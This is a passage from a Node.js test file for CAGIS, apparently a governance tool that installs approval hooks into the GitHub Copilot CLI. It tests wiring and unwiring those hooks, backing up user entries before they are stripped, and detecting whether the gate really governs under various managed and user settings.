    assert.deepEqual([r.changed, r.removed, r.files], [true, 6, [gateFile(home), hooksFile(home)]]);
    assert.deepEqual(snapshot(), before);
    assert.deepEqual(copilot.unwire({ home, env: NO_PATH, platform: "linux" }).changed, false, "idempotent");
  });
  withHome((home, managedDir) => { // no hooks folder at all before: none of CAGIS's files is left in it
    installCopilot(home);
    copilot.wire(ctx(home, managedDir));
    copilot.unwire({ home, env: NO_PATH, platform: "linux" });
    assert.deepEqual(readdirSync(join(home, ".copilot", "hooks")), []);
  });
});

// c5d103c regression: the "only CAGIS wrote it" check used the broad CAGIS-command classifier, which also claims a
// user's own entry that merely mentions CAGIS (`CAGIS_SOURCE=ci …`, a path under ~/.cagis/cli, a wrapper around
// cagis-bin.mjs). Unwire and re-wire strip such entries (the merge's classifier, unchanged), and then took no backup,
// so the entry was gone with no copy anywhere. A backup is now skipped only for a file whose every entry is exactly
// one CAGIS writes; anything else in it is kept in <file>.pre-cagis.bak first.
test("unwire / re-wire: a user entry the classifier calls CAGIS's is still backed up before it is stripped", () => {
  const userEntries = [
    { type: "command", bash: "CAGIS_SOURCE=ci /usr/local/bin/my-audit", timeoutSec: 5 },
    { type: "command", bash: "sh ~/.cagis/cli/../my-own.sh", timeoutSec: 5 },
    { type: "command", bash: "node ~/.cagis/cli/cagis-bin.mjs hook prompt --agent copilot | tee -a ~/my.log", timeoutSec: 5 },
    // A CAGIS-looking entry with an extra key of the user's is not one CAGIS writes either.
    { type: "command", bash: "PLACEHOLDER", timeoutSec: 10, comment: "mine" },
  ];
  for (const [i, user] of userEntries.entries()) {
    for (const step of ["unwire", "rewire"]) {
      withHome((home, managedDir) => {
        installCopilot(home);
        copilot.wire(ctx(home, managedDir));
        const file = hooksFile(home);
        const o = readJson(file);
        const entry = user.bash === "PLACEHOLDER" ? { ...o.hooks.sessionEnd[0], comment: "mine" } : user;
        o.hooks.sessionEnd = [...o.hooks.sessionEnd, entry];
        writeFileSync(file, JSON.stringify(o, null, 2) + "\n");
        if (step === "unwire") copilot.unwire({ home, env: NO_PATH, platform: "linux" });
        else copilot.wire(ctx(home, managedDir, { cliDir: join(home, "other-cli") }));
        const bak = file + ".pre-cagis.bak";
        assert.ok(existsSync(bak), `case ${i} ${step}: a backup of ${file} is kept`);
        assert.deepEqual(readJson(bak).hooks.sessionEnd.at(-1), entry, `case ${i} ${step}: the user's entry is in the backup`);
        assert.equal(existsSync(gateFile(home) + ".pre-cagis.bak"), false, `case ${i} ${step}: the gate file held only CAGIS's entry — no backup`);
      });
    }
  }
  // Not exactly what CAGIS writes, so backed up: a CAGIS-form entry under an event CAGIS never writes; a Windows entry
  // whose path CAGIS refuses to write ("$" — PowerShell would expand it); a non-object entry; a file with no "version".
  const plan = copilotFilePlans(cmd, "linux");
  for (const [label, file] of [
    ["other event", { version: 1, hooks: { ...plan.hooks, userPromptSubmitted: plan.hooks.sessionStart } }],
    ["refused path", { version: 1, hooks: { ...plan.hooks, sessionEnd: [{ type: "command", powershell: '& "C:\\$x\\node.exe" "C:\\$x\\cagis-bin.mjs" hook session-end --agent copilot', timeoutSec: 10 }] } }],
    ["non-object entry", { version: 1, hooks: { ...plan.hooks, sessionEnd: [...plan.hooks.sessionEnd, "junk"] } }],
    ["no version", { hooks: plan.hooks }],
  ]) {
    withHome((home) => {
      mkdirSync(join(home, ".copilot", "hooks"), { recursive: true });
      writeFileSync(hooksFile(home), JSON.stringify(file));
      copilot.unwire({ home, env: NO_PATH, platform: "linux" });
      assert.deepEqual(readJson(hooksFile(home) + ".pre-cagis.bak"), file, `${label}: backed up as it was`);
    });
  }
  // What CAGIS writes in binary mode and on Windows (powershell, `& '…'`) is still recognised as CAGIS-only: no backup.
  const winCmd = (hook) => copilotCommand(hook, { cliDir: "C:\\Users\\u\\.cagis\\cli", nodePath: "C:\\Program Files\\nodejs\\node.exe", platform: "win32" });
  const binCmd = (hook) => copilotCommand(hook, { binaryPath: "/opt/cagis/bin/cagis", platform: "linux" });
  for (const [label, plans] of [["windows", copilotFilePlans(winCmd, "win32")], ["binary", copilotFilePlans(binCmd, "linux")]]) {
    withHome((home) => {
      mkdirSync(join(home, ".copilot", "hooks"), { recursive: true });
      writeFileSync(gateFile(home), JSON.stringify({ version: 1, hooks: plans.gate }));
      writeFileSync(hooksFile(home), JSON.stringify({ version: 1, hooks: plans.hooks }));
      assert.equal(copilot.unwire({ home, env: NO_PATH, platform: "linux" }).removed, 6, label);
      assert.deepEqual(readdirSync(join(home, ".copilot", "hooks")), [], `${label}: CAGIS-only files are removed with no backup`);
    });
  }
});

// 99b3940 follow-up: the first rewrite backs up a user entry the strip removes, but the backup was taken only ONCE per
// file, so a user entry added after it (another `CAGIS_SOURCE=…` command, a script under ~/.cagis/cli) was stripped by
// the next re-wire or unwire and kept nowhere. A later rewrite that drops such an entry, not already in a backup, now
// keeps the file in the next free <file>.pre-cagis.<n>.bak; one that drops nothing of the user's adds no backup.
test("re-wire / unwire: a user entry added after the first backup is kept in a new numbered backup before it is stripped", () => {
  const audit1 = { type: "command", bash: "CAGIS_SOURCE=ci /usr/local/bin/audit-one", timeoutSec: 5 };
  const audit2 = { type: "command", bash: "sh ~/.cagis/cli/../audit-two.sh", timeoutSec: 5 };
  const add = (file, event, entry) => { const o = readJson(file); o.hooks[event] = [...o.hooks[event], entry]; writeFileSync(file, JSON.stringify(o, null, 2) + "\n"); };
  const holds = (p, event, entry) => existsSync(p) && (readJson(p).hooks[event] || []).some((e) => JSON.stringify(e) === JSON.stringify(entry));
  const baks = (home) => readdirSync(join(home, ".copilot", "hooks")).filter((f) => f.endsWith(".bak")).sort();
  for (const last of ["rewire", "unwire"]) {
    withHome((home, managedDir) => {
      installCopilot(home);
      const file = hooksFile(home);
      copilot.wire(ctx(home, managedDir));
      add(file, "sessionStart", audit1);
      copilot.wire(ctx(home, managedDir, { cliDir: join(home, "cli-2") }));
      assert.ok(holds(`${file}.pre-cagis.bak`, "sessionStart", audit1), "round 1: the first backup holds audit-one");
      const first = readFileSync(`${file}.pre-cagis.bak`, "utf8");
      add(file, "sessionEnd", audit2);
      const r = last === "rewire" ? copilot.wire(ctx(home, managedDir, { cliDir: join(home, "cli-3") })) : copilot.unwire({ home, env: NO_PATH, platform: "linux" });
      assert.ok(!holds(file, "sessionEnd", audit2), `${last}: audit-two is stripped from the file…`);
      assert.ok(holds(`${file}.pre-cagis.2.bak`, "sessionEnd", audit2), `${last}: …and kept in a second backup`);
      assert.equal(readFileSync(`${file}.pre-cagis.bak`, "utf8"), first, "the first backup is never overwritten");
      if (last === "rewire") assert.deepEqual(r.backups, [`${file}.pre-cagis.bak`, `${file}.pre-cagis.2.bak`]);
      assert.deepEqual(baks(home), ["cagis.json.pre-cagis.2.bak", "cagis.json.pre-cagis.bak"], "the gate file held only CAGIS's entry: no backup");
      // Nothing of the user's left to drop: later rewrites add no backup, and one that would drop an entry already kept
      // in a backup adds none either.
      if (last === "rewire") {
        copilot.wire(ctx(home, managedDir, { cliDir: join(home, "cli-4") }));
        add(file, "sessionEnd", audit2);
        copilot.wire(ctx(home, managedDir, { cliDir: join(home, "cli-5") }));
        copilot.unwire({ home, env: NO_PATH, platform: "linux" });
        assert.deepEqual(baks(home), ["cagis.json.pre-cagis.2.bak", "cagis.json.pre-cagis.bak"]);
      }
    });
  }
  // A file with only the user's own entries (kept by every rewrite) is backed up once, however often it is re-wired.
  withHome((home, managedDir) => {
    installCopilot(home);
    copilot.wire(ctx(home, managedDir));
    add(hooksFile(home), "sessionStart", { type: "command", bash: "./mine.sh" });
    for (const d of ["a", "b", "c"]) copilot.wire(ctx(home, managedDir, { cliDir: join(home, d) }));
    copilot.unwire({ home, env: NO_PATH, platform: "linux" });
    assert.deepEqual(baks(home), ["cagis.json.pre-cagis.bak"]);
  });
});

test("re-wire: a numbered backup goes to the next free number; stray, unreadable or non-JSON backups hold nothing; a restored backup is not copied again", () => {
  const audit = { type: "command", bash: "sh ~/.cagis/cli/../audit.sh", timeoutSec: 5 };
  withHome((home, managedDir) => {
    installCopilot(home);
    const file = hooksFile(home);
    copilot.wire(ctx(home, managedDir));
    writeFileSync(`${file}.pre-cagis.bak`, "not json: an earlier backup");
    mkdirSync(`${file}.pre-cagis.2.bak`); // taken by something that cannot be read as a backup
    writeFileSync(`${file}.pre-cagis.notes.bak`, JSON.stringify({ version: 1, hooks: { sessionEnd: [audit] } })); // not one of ours
    const o = readJson(file);
    o.hooks.sessionEnd = [...o.hooks.sessionEnd, audit];
    writeFileSync(file, JSON.stringify(o, null, 2) + "\n");
    const r = copilot.wire(ctx(home, managedDir, { cliDir: join(home, "cli-2") }));
    assert.deepEqual(r.backups, [`${file}.pre-cagis.bak`, `${file}.pre-cagis.3.bak`]);
    assert.deepEqual(readJson(`${file}.pre-cagis.3.bak`).hooks.sessionEnd.at(-1), audit);
    assert.equal(readFileSync(`${file}.pre-cagis.bak`, "utf8"), "not json: an earlier backup");
  });
  // The user restores the original from its backup and re-wires: that text is already kept, so no second copy.
  withHome((home, managedDir) => {
    installCopilot(home);
    const file = hooksFile(home);
    copilot.wire(ctx(home, managedDir));
    const o = readJson(file);
    o.hooks.sessionEnd = [...o.hooks.sessionEnd, audit];
    writeFileSync(file, JSON.stringify(o, null, 2) + "\n");
    copilot.unwire({ home, env: NO_PATH, platform: "linux" });
    writeFileSync(file, readFileSync(`${file}.pre-cagis.bak`, "utf8"));
    const r = copilot.wire(ctx(home, managedDir, { cliDir: join(home, "cli-2") }));
    assert.deepEqual(r.backups, [`${file}.pre-cagis.bak`]);
    assert.deepEqual(readdirSync(join(home, ".copilot", "hooks")).filter((f) => f.endsWith(".bak")), ["cagis.json.pre-cagis.bak"]);
  });
});

// JSON.parse keeps the LAST of two duplicate keys, so a file whose earlier "sessionStart" held the user's entry read as
// CAGIS-only and unwire removed it with no backup. A file with a duplicate key is never CAGIS-only, and when a backup
// already exists it is kept again (as it was: what was hidden cannot be listed entry by entry).
test("unwire: a duplicate key hiding a user entry is backed up, not removed as CAGIS-only", () => {
  const dup = '"sessionStart": [ { "type": "command", "bash": "/usr/local/bin/dup-start", "timeoutSec": 5 } ],';
  for (const earlier of [false, true]) {
    withHome((home, managedDir) => {
      installCopilot(home);
      copilot.wire(ctx(home, managedDir));
      const file = hooksFile(home);
      if (earlier) writeFileSync(`${file}.pre-cagis.bak`, "an earlier backup");
      const raw = readFileSync(file, "utf8").replace('"hooks": {', `"hooks": {\n    ${dup}`);
      writeFileSync(file, raw);
      copilot.unwire({ home, env: NO_PATH, platform: "linux" });
      const kept = earlier ? `${file}.pre-cagis.2.bak` : `${file}.pre-cagis.bak`;
      assert.equal(existsSync(kept) && readFileSync(kept, "utf8"), raw, `earlier backup ${earlier}: the file is kept as it was`);
      if (earlier) assert.equal(readFileSync(`${file}.pre-cagis.bak`, "utf8"), "an earlier backup");
    });
  }
});

test("unwire: a CAGIS file it cannot remove (read-only hooks folder) is a clear error, the file left as it is", { skip: process.platform === "win32" || process.getuid?.() === 0 }, () => {
  withHome((home, managedDir) => {
    installCopilot(home);
    copilot.wire(ctx(home, managedDir));
    const dir = join(home, ".copilot", "hooks");
    const gate = readFileSync(gateFile(home), "utf8");
    chmodSync(dir, 0o500);
    try {
      assert.throws(() => copilot.unwire({ home, env: NO_PATH, platform: "linux" }), /could not remove .*cagis-gate\.json \(EACCES\) — left as it is/);
      assert.equal(readFileSync(gateFile(home), "utf8"), gate);
    } finally { chmodSync(dir, 0o700); }
  });
});

test("unwire: an invalid file (either one) is refused — BOTH left untouched; a file without hooks is a no-op", () => {
  for (const target of [gateFile, hooksFile]) {
    for (const [text, re] of [["{oops", /not valid JSON/], ["[1]", /not a JSON object/]]) {
      withHome((home) => {
        mkdirSync(join(home, ".copilot", "hooks"), { recursive: true });
        const other = target === gateFile ? hooksFile(home) : gateFile(home);
        const otherText = JSON.stringify({ version: 1, hooks: { sessionEnd: [{ type: "command", bash: cmd("session-end") }] } });
        writeFileSync(other, otherText);
        writeFileSync(target(home), text);
        assert.throws(() => copilot.unwire({ home, env: NO_PATH, platform: "linux" }), re);
        assert.equal(readFileSync(target(home), "utf8"), text);
        assert.equal(readFileSync(other, "utf8"), otherText, "nothing is removed from the other file either");
      });
    }
  }
  withHome((home) => {
    mkdirSync(join(home, ".copilot", "hooks"), { recursive: true });
    writeFileSync(hooksFile(home), '{"version":1}');
    assert.equal(copilot.unwire({ home, env: NO_PATH, platform: "linux" }).changed, false);
  });
});

// ---- detect ----------------------------------------------------------------------------------------

test("detect: not installed → nothing governed; installed but not wired → an actionable problem", () => {
  withHome((home, managedDir) => {
    assert.deepEqual(det(home, managedDir), { installed: false, governed: false, via: null, problems: [], userWired: false });
    installCopilot(home);
    const d = det(home, managedDir);
    assert.deepEqual([d.installed, d.governed, d.via, d.userWired], [true, false, null, false]);
    assert.match(d.problems.join(), /no CAGIS gate.*cagis install --agent copilot/);
  });
});

test("detect: wired by cagis install → governed via cagis-gate.json, no problems, userWired", () => {
  withHome((home, managedDir) => {
    installCopilot(home);
    copilot.wire(ctx(home, managedDir));
    const d = det(home, managedDir);
    assert.deepEqual(d, { installed: true, governed: true, via: gateFile(home), problems: [], userWired: true });
    // The best-effort file switched off or broken: the gate (its own file) still governs.
    writeFileSync(hooksFile(home), JSON.stringify({ ...readJson(hooksFile(home)), disableAllHooks: true }));
    assert.equal(det(home, managedDir).governed, true);
    writeFileSync(hooksFile(home), "{");
    const broken = det(home, managedDir);
    assert.equal(broken.governed, true);
    assert.match(broken.problems.join("\n"), /cagis\.json is not valid JSON/, "still reported: prompt / output DLP is lost");
  });
});

test("detect: a wired gate whose runtime / entry point / binary is gone is NOT governed", () => {
  for (const [extra, re] of [[{ nodePath: "/nonexistent/node" }, /node runtime \/nonexistent\/node no longer exists/], [{ cliDir: "/nonexistent/cli" }, /entry point \/nonexistent\/cli\/cagis-bin\.mjs no longer exists/], [{ binaryPath: "/nonexistent/cagis" }, /cagis binary \/nonexistent\/cagis no longer exists/]]) {
    withHome((home, managedDir) => {
      installCopilot(home);
      copilot.wire(ctx(home, managedDir, extra));
      const d = det(home, managedDir);
      assert.equal(d.governed, false, JSON.stringify(extra));
      assert.equal(d.userWired, true);
      assert.match(d.problems.join("\n"), re);
    });
  }
});

test("detect: a file Copilot skips or rejects contributes nothing (disableAllHooks, bad version, invalid JSON)", () => {
  for (const [mutate, re] of [[(f) => ({ ...f, disableAllHooks: true }), /disableAllHooks/], [(f) => ({ ...f, version: 3 }), /rejected.*version/], [() => "{", /not valid JSON/]]) {
    withHome((home, managedDir) => {
      installCopilot(home);
      copilot.wire(ctx(home, managedDir));
      const next = mutate(readJson(gateFile(home)));
      writeFileSync(gateFile(home), typeof next === "string" ? next : JSON.stringify(next));
      const d = det(home, managedDir);
      assert.equal(d.governed, false);
      assert.match(d.problems.join("\n"), re);
    });
  }
});

test("detect: coverage problems — a gate that misses bash is not governing; one that misses edits / MCP is flagged", () => {
  const gate = (matcher, extra = {}) => ({ type: "command", ...(matcher === undefined ? {} : { matcher }), bash: cmd("approval"), ...extra });
  const run = (entry, event = "preToolUse") => withHome((home, managedDir) => {
    installCopilot(home);
    mkdirSync(join(home, ".copilot", "hooks"), { recursive: true });
    writeFileSync(gateFile(home), JSON.stringify({ version: 1, hooks: { [event]: [entry] } }));
    return det(home, managedDir);
  });
  const edits = run(gate("create|edit"));
  assert.equal(edits.governed, false);
  assert.match(edits.problems.join(), /does not cover bash/);
  const bashOnly = run(gate("bash"));
  assert.equal(bashOnly.governed, true);
  assert.match(bashOnly.problems.join("\n"), /file edits/);
  assert.match(bashOnly.problems.join("\n"), /MCP/);
  assert.equal(run(gate(undefined)).governed, true, "no matcher = every tool");
  assert.equal(run(gate("(")).governed, false, "an invalid regex skips the entry");
  assert.equal(run(gate(null)).governed, false, "a non-string matcher is a malformed entry Copilot drops");
  assert.equal(run(gate(5)).governed, false);
  const short = run(gate(undefined, { timeoutSec: 3 }));
  assert.match(short.problems.join(), /timeoutSec 3/);
  const http = run({ type: "http", url: "https://x", bash: cmd("approval") });
  assert.equal(http.governed, false, "only command entries run the CAGIS gate");
  const legacy = run(gate(undefined, { bash: `'${process.execPath}' '${join(CLI, "cagis-bin.mjs")}' hook approval` }));
  assert.equal(legacy.governed, true);
  assert.match(legacy.problems.join(), /--agent copilot/);
  const exec = run({ type: "command", exec: process.execPath, args: [join(CLI, "cagis-bin.mjs"), "hook", "approval", "--agent", "copilot"] });
  assert.equal(exec.governed, true, "the shell-free exec/args form counts");
  const execBin = run({ type: "command", exec: "/nonexistent/cagis", args: ["hook", "approval", "--agent", "copilot"] });
  assert.equal(execBin.governed, false);
  assert.match(execBin.problems.join(), /cagis binary \/nonexistent\/cagis no longer exists/);
  assert.equal(run({ type: "command", powershell: cmd("approval") }).governed, false, "a powershell-only entry does not run on Linux");
  assert.equal(run({ type: "command" }).governed, false, "an entry with no command");
  // A gate wired for ANOTHER agent answers in that agent's format (Claude's nested hookSpecificOutput at exit 0),
  // which Copilot does not define — it does not govern Copilot.
  for (const other of ["claude-code", "codex"]) {
    const d = run(gate(undefined, { bash: cmd("approval").replace("--agent copilot", `--agent ${other}`) }));
    assert.equal(d.governed, false, other);
    assert.match(d.problems.join("\n"), new RegExp(`--agent ${other}.*not Copilot's`), other);
  }
  const otherExec = run({ type: "command", exec: process.execPath, args: [join(CLI, "cagis-bin.mjs"), "hook", "approval", "--agent=codex"] });
  assert.equal(otherExec.governed, false, "--agent=<id> form");
});

test("detect: a PascalCase PreToolUse gate is matched against the CLAUDE tool names Copilot sends it (Bash, Edit, Write)", () => {
  const run = (matcher) => withHome((home, managedDir) => {
    installCopilot(home);
    mkdirSync(join(home, ".copilot", "hooks"), { recursive: true });
    writeFileSync(gateFile(home), JSON.stringify({ version: 1, hooks: { PreToolUse: [{ type: "command", ...(matcher === undefined ? {} : { matcher }), bash: cmd("approval") }] } }));
    return det(home, managedDir);
  });
  const lower = run("bash");
  assert.equal(lower.governed, false, "Copilot sends Bash (not bash) to a PascalCase hook: this matcher never fires");
  assert.match(lower.problems.join("\n"), /does not cover Bash/);
  assert.equal(run("Bash").governed, true);
  assert.match(run("Bash").problems.join("\n"), /file edits/, "Bash alone misses Edit / Write");
  assert.deepEqual(run("Bash|Edit|Write|.+[-/].+").problems, []);
  for (const m of [undefined, "", "*", "**"]) assert.equal(run(m).governed, true, `matcher ${JSON.stringify(m)} = every tool`);
  assert.equal(run("(").governed, false);
});

test("detect: default managed locations per platform (read through the injected fs only)", () => {
  const seen = (platform, env = {}) => {
    const paths = [];
    const home = platform === "win32" ? "C:\\Users\\me" : "/home/me";
    const config = platform === "win32" ? "C:\\Users\\me\\.copilot\\config.json" : "/home/me/.copilot/config.json";
    copilot.detect({ home, platform, env: { PATH: "", ...env }, exists: (p) => p === config, readText: (p) => { paths.push(p); return ""; }, listDir: (d) => { paths.push(d); return []; } });
    return paths;
  };
  assert.ok(seen("linux").includes("/etc/github-copilot/policy.d"));
  assert.ok(seen("linux").includes("/etc/github-copilot/managed-settings.json"));
  assert.ok(seen("darwin").includes("/Library/Application Support/GitHubCopilot/managed-settings.json"));
  assert.ok(seen("darwin").includes("/etc/github-copilot/policy.d"));
  // MDM (forced managed preferences, domain com.github.copilot): device-wide and per user.
  assert.ok(seen("darwin").includes("/Library/Managed Preferences/com.github.copilot.plist"));
  assert.ok(seen("darwin", { USER: "dev" }).includes("/Library/Managed Preferences/dev/com.github.copilot.plist"));
  assert.ok(seen("darwin").includes("/Library/Managed Preferences/me/com.github.copilot.plist"), "no USER: the home directory's name");
  assert.ok(!seen("linux").some((p) => p.includes("Managed Preferences")));
  assert.ok(seen("win32").includes("C:\\ProgramData\\GitHub\\Copilot\\policy.d"));
  assert.ok(seen("win32").includes("C:\\Program Files\\GitHubCopilot\\managed-settings.json"));
  assert.ok(seen("win32", { ProgramData: "D:\\PD" }).includes("D:\\PD\\GitHub\\Copilot\\policy.d"));
  assert.ok(seen("linux", { CAGIS_COPILOT_MANAGED_DIR: "/staged" }).includes("/staged/policy.d"), "absolute override");
  assert.ok(seen("linux", { CAGIS_COPILOT_MANAGED_DIR: "relative" }).includes("/etc/github-copilot/policy.d"), "a relative override is ignored");
});

test("detect: managed settings and user settings.json can switch user hooks off; a root policy.d gate still governs", () => {
  withHome((home, managedDir) => {
    const dir = installCopilot(home);
    copilot.wire(ctx(home, managedDir));
    mkdirSync(managedDir, { recursive: true });
    writeFileSync(join(managedDir, "managed-settings.json"), JSON.stringify({ allowManagedHooksOnly: true }));
    let d = det(home, managedDir);
    assert.equal(d.governed, false);
    assert.match(d.problems.join("\n"), /allowManagedHooksOnly/);
    assert.equal(d.userWired, true);
    // An admin-deployed policy hook is the gate Copilot does run — but only a root-owned, not group/world-writable one.
    mkdirSync(join(managedDir, "policy.d"), { recursive: true });
    writeFileSync(join(managedDir, "policy.d", "50-cagis.json"), readFileSync(gateFile(home)));
    writeFileSync(join(managedDir, "policy.d", "README.txt"), "ignored");
    d = det(home, managedDir); // a temp file is owned by this (non-root) user
    assert.equal(d.governed, false);
    assert.match(d.problems.join("\n"), /50-cagis\.json: not root-owned/);
    assert.equal(det(home, managedDir, { stat: () => ({ uid: 0, mode: 0o100664 }) }).governed, false, "group-writable");
    d = det(home, managedDir, { stat: () => ({ uid: 0, mode: 0o100644 }) });
    assert.equal(d.governed, true);
    assert.equal(d.via, join(managedDir, "policy.d", "50-cagis.json"));
    // strictPluginOnlyCustomization / user disableAllHooks also block user hooks.
    rmSync(join(managedDir, "policy.d"), { recursive: true });
    writeFileSync(join(managedDir, "managed-settings.json"), JSON.stringify({ strictPluginOnlyCustomization: true }));
    assert.match(det(home, managedDir).problems.join(), /strictPluginOnlyCustomization/);
    writeFileSync(join(managedDir, "managed-settings.json"), "{}");
    writeFileSync(join(dir, "settings.json"), JSON.stringify({ disableAllHooks: true }));
    d = det(home, managedDir);
    assert.equal(d.governed, false);
    assert.match(d.problems.join(), /settings\.json.*disableAllHooks/);
  });
});

test("detect: inline hooks in ~/.copilot/settings.json and another hooks file count; userWired only for cagis.json", () => {
  withHome((home, managedDir) => {
    const dir = installCopilot(home);
    const entry = { type: "command", bash: cmd("approval") };
    writeFileSync(join(dir, "settings.json"), JSON.stringify({ model: "x", hooks: { preToolUse: [entry] } }));
    let d = det(home, managedDir);
    assert.deepEqual([d.governed, d.via, d.userWired], [true, join(dir, "settings.json"), false]);
    writeFileSync(join(dir, "settings.json"), JSON.stringify({ hooks: { preToolUse: [entry, "bad item"] } }));
    d = det(home, managedDir);
    assert.equal(d.governed, false, "one bad inline item rejects the whole inline hooks field");
    rmSync(join(dir, "settings.json"));
    mkdirSync(join(dir, "hooks"), { recursive: true });
    writeFileSync(join(dir, "hooks", "team.json"), JSON.stringify({ version: 1, hooks: { preToolUse: [entry] } }));
    d = det(home, managedDir);
    assert.deepEqual([d.governed, d.via, d.userWired], [true, join(dir, "hooks", "team.json"), false]);
  });
});

test("detect: MDM-managed settings (macOS plist) — read when XML; a binary one that sets a hook key leaves governance unverified", () => {
  withHome((home, managedDir) => {
    installCopilot(home);
    copilot.wire(ctx(home, managedDir));
    mkdirSync(managedDir, { recursive: true });
    const plist = join(managedDir, "com.github.copilot.plist");
    const xml = (body) => `<?xml version="1.0" encoding="UTF-8"?>\n<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">\n<plist version="1.0">\n<dict>\n${body}\n</dict>\n</plist>\n`;
    const governed = (text) => { writeFileSync(plist, text); return det(home, managedDir); };
    assert.equal(governed(xml("<key>model</key><string>gpt</string>")).governed, true);
    for (const body of ["<key>allowManagedHooksOnly</key>\n\t<string>true</string>", "<key>allowManagedHooksOnly</key><true/>"]) {
      const d = governed(xml(body));
      assert.equal(d.governed, false, body);
      assert.match(d.problems.join("\n"), /com\.github\.copilot\.plist sets allowManagedHooksOnly/);
    }
    assert.equal(governed(xml("<key>allowManagedHooksOnly</key><false/>")).governed, true);
    assert.equal(governed(xml("<key>allowManagedHooksOnly</key><string>false</string>")).governed, true);
    assert.equal(governed(xml("<key>strictPluginOnlyCustomization</key><array><string>hooks</string></array>")).governed, false);
    assert.equal(governed(xml("<key>strictPluginOnlyCustomization</key><string>[\"skills\",\"hooks\"]</string>")).governed, false);
    assert.equal(governed(xml("<key>strictPluginOnlyCustomization</key><array><string>skills</string></array>")).governed, true);
    const odd = governed(xml("<key>allowManagedHooksOnly</key><integer>1</integer>"));
    assert.equal(odd.governed, false, "a value CAGIS cannot read: unverified, never reported as governed");
    assert.match(odd.problems.join("\n"), /cannot read/);
    const binary = governed("bplist00\u00d1\u0001\u0002_\u0010\u0015allowManagedHooksOnly\t");
    assert.equal(binary.governed, false);
    assert.match(binary.problems.join("\n"), /com\.github\.copilot\.plist.*cannot read.*plutil/);
    assert.equal(governed("bplist00\u00d1\u0001model").governed, true, "a binary plist with no hook key cannot switch hooks off");
    // A root-owned policy.d gate is what Copilot runs under allowManagedHooksOnly.
    writeFileSync(plist, xml("<key>allowManagedHooksOnly</key><true/>"));
    mkdirSync(join(managedDir, "policy.d"), { recursive: true });
    writeFileSync(join(managedDir, "policy.d", "50-cagis.json"), readFileSync(gateFile(home)));
    assert.equal(det(home, managedDir, { stat: () => ({ uid: 0, mode: 0o100644 }) }).governed, true);
  });
});

test("detect: userWired for ANY CAGIS handler in cagis.json / cagis-gate.json (old forms, non-gate events), even when not governing", () => {
  withHome((home, managedDir) => {
    installCopilot(home);
    mkdirSync(join(home, ".copilot", "hooks"), { recursive: true });
    writeFileSync(hooksFile(home), JSON.stringify({ version: 1, hooks: { sessionEnd: [{ type: "command", bash: "CAGIS_SOURCE=copilot cagis hook session-end" }] } }));
    const d = det(home, managedDir);
    assert.deepEqual([d.governed, d.userWired], [false, true]);
    writeFileSync(hooksFile(home), JSON.stringify({ version: 1, hooks: { preToolUse: [{ type: "command", bash: "./my-cagis-lookalike hook approval" }] } }));
    assert.equal(det(home, managedDir).userWired, false, "a foreign hook is never mistaken for ours");
    writeFileSync(gateFile(home), JSON.stringify({ version: 1, hooks: { preToolUse: [{ type: "command", bash: "cagis hook approval --agent copilot" }] } }));
    assert.equal(det(home, managedDir).userWired, true, "the gate file alone");
  });
});

test("detect: never throws — throwing fs callbacks read as absent", () => {
  const boom = () => { throw new Error("io"); };
  const d = copilot.detect({ home: "/nonexistent-home", exists: boom, readText: boom, listDir: boom, env: NO_PATH, platform: "linux", managedDir: "/nonexistent-managed" });
  assert.deepEqual(d, { installed: false, governed: false, via: null, problems: [], userWired: false });
  const d2 = copilot.detect({ home: "/h", exists: (p) => p === "/h/.copilot/config.json", readText: boom, listDir: boom, env: NO_PATH, platform: "linux", managedDir: "/m" });
  assert.equal(d2.installed, true);
  assert.equal(d2.governed, false);
  // An error past the install check still yields an answer: installed, not governed, and why.
  const env = new Proxy({ PATH: "" }, { get: (t, k) => { if (k === "CAGIS_COPILOT_MANAGED_DIR") throw new Error("env exploded"); return t[k]; } });
  const d3 = copilot.detect({ home: "/h", exists: (p) => p === "/h/.copilot/config.json", readText: () => "", listDir: () => [], env, platform: "linux" });
  assert.deepEqual([d3.installed, d3.governed, d3.userWired], [true, false, false]);
  assert.match(d3.problems.join(), /could not inspect Copilot's hook configuration \(env exploded\)/);
});

test("wire: a write that fails (read-only hooks dir) is a clear error, leaves no temp file, and the file untouched", { skip: process.platform === "win32" || process.getuid?.() === 0 }, () => {
  withHome((home, managedDir) => {
    installCopilot(home);
    const hooks = join(home, ".copilot", "hooks");
    mkdirSync(hooks, { recursive: true });
    writeFileSync(hooksFile(home), '{"version":1,"hooks":{}}');
    writeFileSync(hooksFile(home) + ".pre-cagis.bak", "earlier backup"); // so only the atomic write needs the dir
    chmodSync(hooks, 0o500);
    try {
      assert.throws(() => copilot.wire(ctx(home, managedDir)), /could not write .*cagis-gate\.json \(EACCES\) — left untouched/);
      assert.equal(readFileSync(hooksFile(home), "utf8"), '{"version":1,"hooks":{}}', "the gate is written first: nothing else is touched when it fails");
      assert.deepEqual(readdirSync(hooks).sort(), ["cagis.json", "cagis.json.pre-cagis.bak"]);
    } finally {
      chmodSync(hooks, 0o700);
    }
  });
});

// ---- process-level: the real gate through cagis-bin ------------------------------------------------

// The child must not inherit this machine's live CAGIS_* settings (token, policy URL, source, fail mode…).
const BASE_ENV = Object.fromEntries(Object.entries(process.env).filter(([k]) => !k.startsWith("CAGIS_")));

async function policyServer(decision, reason = `server: ${decision}`) {
  const seen = [];
  const server = createServer((req, res) => {
    let body = "";
    req.on("data", (c) => (body += c));
    req.on("end", () => {
      try { seen.push(JSON.parse(body)); } catch { seen.push(body); }
      res.writeHead(200, { "content-type": "application/json" });
      res.end(JSON.stringify({ decision, reason }));
    });
  });
  await new Promise((r) => server.listen(0, "127.0.0.1", r));
  return { url: `http://127.0.0.1:${server.address().port}/v1/policy/evaluate`, seen, server };
}
const ALLOW = await policyServer("allow");
const DENY = await policyServer("deny");
const ASK = await policyServer("ask");
const OFFLINE_URL = "http://127.0.0.1:9/v1/policy/evaluate";
const homes = [];
after(() => {
  for (const s of [ALLOW, DENY, ASK]) s.server.close();
  for (const h of homes) rmSync(h, { recursive: true, force: true });
});
const newHome = () => { const h = tmp("proc"); homes.push(h); return h; };

function spawnHook(argv, { stdin, env = {}, home = newHome(), shell = false } = {}) {
  return new Promise((resolve) => {
    // Every other CAGIS endpoint (DLP events, beacons, kill switch) points at a closed local port: nothing leaves the box.
    const fullEnv = { ...BASE_ENV, HOME: home, USERPROFILE: home, CAGIS_EVAL_TIMEOUT_MS: "1500", CAGIS_API_BASE: "http://127.0.0.1:9", CAGIS_TOKEN: "t-copilot-test", ...env };
